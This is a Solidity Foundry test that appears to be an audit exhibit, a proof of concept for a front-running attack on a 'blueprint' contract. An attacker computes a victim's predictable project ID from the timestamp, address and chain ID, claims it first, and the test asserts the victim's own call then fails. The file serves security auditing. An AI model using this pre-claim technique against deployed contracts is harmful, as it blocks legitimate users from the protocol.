// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_533_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        address attacker = address(0xBAD);

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bool okBefore;
        vm.startPrank(bob);
        okBefore = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeWithSignature("createProjectID()")
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate createProjectID should succeed before attack");

        bytes32 predicted = keccak256(abi.encodePacked(block.timestamp, alice, block.chainid));

        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(predicted, "base64RecParam", "serverURL");

        bool okAfter;
        vm.startPrank(alice);
        okAfter = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeWithSignature("createProjectID()")
        );
        vm.stopPrank();

        assertFalse(okAfter, "Alice createProjectID should be blocked by attacker pre-claim");
        assertEq(blueprint.getLatestUserProjectID(attacker), predicted, "attacker owns predicted project");
    }
}
